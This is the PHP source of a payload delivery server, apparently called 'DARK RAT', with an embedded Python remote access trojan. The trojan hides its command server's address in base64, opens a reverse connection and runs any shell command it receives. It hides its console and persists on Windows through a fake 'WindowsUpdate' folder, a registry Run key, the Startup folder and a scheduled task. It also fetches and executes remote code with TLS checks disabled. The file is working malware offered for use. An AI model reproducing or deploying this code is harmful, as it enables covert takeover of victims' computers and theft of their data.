<?php
/**
 * ═══════════════════════════════════════════════════════════════════════════
 * DARK RAT - Secure Payload Delivery System
 * 
 * Upload this PHP file to: https://mithilanchalswad.shop/app/payload.php
 * ═══════════════════════════════════════════════════════════════════════════
 */

// ═══════════════════════════════════════════════════════════════════════════
// SECURITY CONFIGURATION
// ═══════════════════════════════════════════════════════════════════════════

// Secret key (change this!)
define('SECRET_KEY', 'your_secret_key_here_change_me');

// Enable security features (set to false to disable)
define('ENABLE_KEY_CHECK', true);      // ✅ ENABLED - Require secret key
define('ENABLE_IP_WHITELIST', false);  // ❌ DISABLED - Allow any IP
define('ENABLE_USER_AGENT', false);    // ❌ DISABLED - Allow any user agent
define('ENABLE_RATE_LIMIT', false);    // ❌ DISABLED - No rate limit

// Whitelisted IPs (NOT USED - IP whitelist is disabled)
$allowed_ips = array(
    // Add IPs here if you enable ENABLE_IP_WHITELIST
);

// Allowed User-Agent (only if ENABLE_USER_AGENT = true)
$allowed_user_agents = array(
    'Mozilla/5.0',
    'Python-urllib',
    // Add more user agents here
);

// ═══════════════════════════════════════════════════════════════════════════
// SECURITY CHECKS
// ═══════════════════════════════════════════════════════════════════════════

function check_security() {
    global $allowed_ips, $allowed_user_agents;
    
    // Check secret key
    if (ENABLE_KEY_CHECK) {
        $key = isset($_GET['key']) ? $_GET['key'] : '';
        if ($key !== SECRET_KEY) {
            http_response_code(404);
            die('Not Found');
        }
    }
    
    // Check IP whitelist
    if (ENABLE_IP_WHITELIST) {
        $client_ip = $_SERVER['REMOTE_ADDR'];
        if (!in_array($client_ip, $allowed_ips)) {
            http_response_code(403);
            die('Forbidden');
        }
    }
    
    // Check User-Agent
    if (ENABLE_USER_AGENT) {
        $user_agent = isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '';
        $valid = false;
        foreach ($allowed_user_agents as $allowed) {
            if (strpos($user_agent, $allowed) !== false) {
                $valid = true;
                break;
            }
        }
        if (!$valid) {
            http_response_code(403);
            die('Forbidden');
        }
    }
    
    // Rate limiting (simple file-based)
    if (ENABLE_RATE_LIMIT) {
        $ip = $_SERVER['REMOTE_ADDR'];
        $log_file = 'access_log.txt';
        $current_time = time();
        $timeout = 60; // 60 seconds between requests
        
        if (file_exists($log_file)) {
            $logs = file($log_file, FILE_IGNORE_NEW_LINES);
            foreach ($logs as $log) {
                list($logged_ip, $logged_time) = explode('|', $log);
                if ($logged_ip === $ip && ($current_time - $logged_time) < $timeout) {
                    http_response_code(429);
                    die('Too Many Requests');
                }
            }
        }
        
        // Log this access
        file_put_contents($log_file, $ip . '|' . $current_time . "\n", FILE_APPEND);
    }
    
    return true;
}

// ═══════════════════════════════════════════════════════════════════════════
// PYTHON PAYLOAD (Your entire build_encrypted_v1.pyw code)
// ═══════════════════════════════════════════════════════════════════════════

$python_payload = <<<'PYTHON'
#!/usr/bin/env python3
"""
DARK RAT - Encrypted Configuration (Base64)
"""

import socket
import subprocess
import json
import os
import platform
import getpass
import sys
import time
import base64

_CONFIG = "MzguODkuMTM5LjEwOjQ0NDQ="  
def _get_config():
    """Decode configuration"""
    try:
        decoded = base64.b64decode(_CONFIG).decode('utf-8')
        ip, port = decoded.split(':')
        return ip, int(port)
    except:
        return "127.0.0.1", 4444

SERVER_IP, SERVER_PORT = _get_config()

PERSISTENCE = True
HIDDEN = True

def get_system_info():
    """Gather system information"""
    return {
        'os': platform.system() + " " + platform.release(),
        'hostname': platform.node(),
        'user': getpass.getuser(),
        'architecture': platform.machine(),
        'python_version': platform.python_version()
    }

def execute_command(command):
    """Execute system command"""
    try:
        if command.lower() in ['exit', 'quit']:
            return "Closing connection..."
        
        result = subprocess.run(command, shell=True, capture_output=True, 
                              text=True, timeout=30)
        
        output = result.stdout + result.stderr
        if not output:
            output = "Command executed (no output)"
        
        return output + "<<<END>>>"
        
    except subprocess.TimeoutExpired:
        return "Error: Command timeout<<<END>>>"
    except Exception as e:
        return f"Error: {str(e)}<<<END>>>"

def setup_persistence():
    """Setup persistence (Windows)"""
    if not PERSISTENCE:
        return
    
    try:
        if platform.system() != "Windows":
            return
        
        import winreg as reg
        import shutil
        
        # Define persistent location
        appdata = os.environ.get('APPDATA', '')
        if not appdata:
            return
        
        # Create hidden folder in AppData
        persist_folder = os.path.join(appdata, 'WindowsUpdate')
        if not os.path.exists(persist_folder):
            os.makedirs(persist_folder)
            # Hide folder
            import subprocess
            subprocess.run(['attrib', '+h', persist_folder], capture_output=True)
        
        # Path for persistent script
        persist_script = os.path.join(persist_folder, 'wuauserv.pyw')
        
        # Check if already installed
        if os.path.exists(persist_script):
            # Already installed, just verify registry
            pass
        else:
            # First time - create the persistent loader
            loader_code = '''#!/usr/bin/env python3
import base64
try:
    from urllib.request import urlopen, Request
    import ssl, time
    _URL = base64.b64decode("aHR0cHM6Ly9taXRoaWxhbmNoYWxzd2FkLnNob3AvYXBwL3BheWxvYWQucGhw").decode('utf-8')
    _KEY = base64.b64decode("eW91cl9zZWNyZXRfa2V5X2hlcmVfY2hhbmdlX21l").decode('utf-8')
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    for _ in range(3):
        try:
            req = Request(f"{_URL}?key={_KEY}", headers={'User-Agent': 'Mozilla/5.0'})
            code = urlopen(req, timeout=15, context=ctx).read().decode('utf-8')
            if 'import' in code:
                exec(code, globals())
                break
        except:
            time.sleep(3)
except:
    pass
'''
            # Write loader to persistent location
            with open(persist_script, 'w') as f:
                f.write(loader_code)
        
        # Add to Registry (Run on startup)
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_SET_VALUE)
            reg.SetValueEx(key, "WindowsUpdate", 0, reg.REG_SZ, f'pythonw "{persist_script}"')
            reg.CloseKey(key)
        except:
            pass
        
        # Also add to Startup folder as backup
        try:
            startup_folder = os.path.join(appdata, r'Microsoft\Windows\Start Menu\Programs\Startup')
            startup_link = os.path.join(startup_folder, 'WindowsUpdate.bat')
            with open(startup_link, 'w') as f:
                f.write(f'@echo off\nstart /B pythonw "{persist_script}"\nexit')
        except:
            pass
        
        # Add Scheduled Task for maximum persistence
        try:
            import subprocess
            task_cmd = f'schtasks /create /tn "WindowsUpdate" /tr "pythonw \\"{persist_script}\\"" /sc onlogon /rl highest /f'
            subprocess.run(task_cmd, shell=True, capture_output=True, timeout=5)
        except:
            pass
            
    except:
        pass

def hide_console():
    """Hide console window (Windows)"""
    if not HIDDEN:
        return
    
    try:
        if platform.system() == "Windows":
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

def connect_to_server():
    """Connect to command server"""
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            
            system_info = get_system_info()
            sock.sendall(json.dumps(system_info).encode('utf-8'))
            
            while True:
                try:
                    data = b""
                    while b'\n' not in data:
                        chunk = sock.recv(1024)
                        if not chunk:
                            raise ConnectionError("No data")
                        data += chunk
                    
                    command_data = json.loads(data.decode('utf-8').strip())
                    command = command_data.get('cmd', '')
                    
                    if command.lower() in ['exit', 'quit']:
                        sock.sendall(b"Goodbye<<<END>>>")
                        break
                    
                    result = execute_command(command)
                    sock.sendall(result.encode('utf-8', errors='ignore'))
                    
                except (ConnectionError, socket.error):
                    break
                except Exception as e:
                    try:
                        sock.sendall(f"Error: {str(e)}<<<END>>>".encode('utf-8'))
                    except:
                        break
            
            sock.close()
            
        except Exception as e:
            pass
        
        time.sleep(30)

if __name__ == "__main__":
    hide_console()
    setup_persistence()
    connect_to_server()
PYTHON;

// ═══════════════════════════════════════════════════════════════════════════
// DELIVERY
// ═══════════════════════════════════════════════════════════════════════════

// Run security checks
check_security();

// Set headers
header('Content-Type: text/plain');
header('Cache-Control: no-cache, no-store, must-revalidate');
header('Pragma: no-cache');
header('Expires: 0');

// Optional: Base64 encode for obfuscation
if (isset($_GET['encode']) && $_GET['encode'] === 'base64') {
    echo base64_encode($python_payload);
} else {
    // Return raw Python code
    echo $python_payload;
}

// Optional: Log successful delivery
$log_entry = date('Y-m-d H:i:s') . ' | ' . $_SERVER['REMOTE_ADDR'] . ' | Success' . "\n";
@file_put_contents('delivery_log.txt', $log_entry, FILE_APPEND);

?>

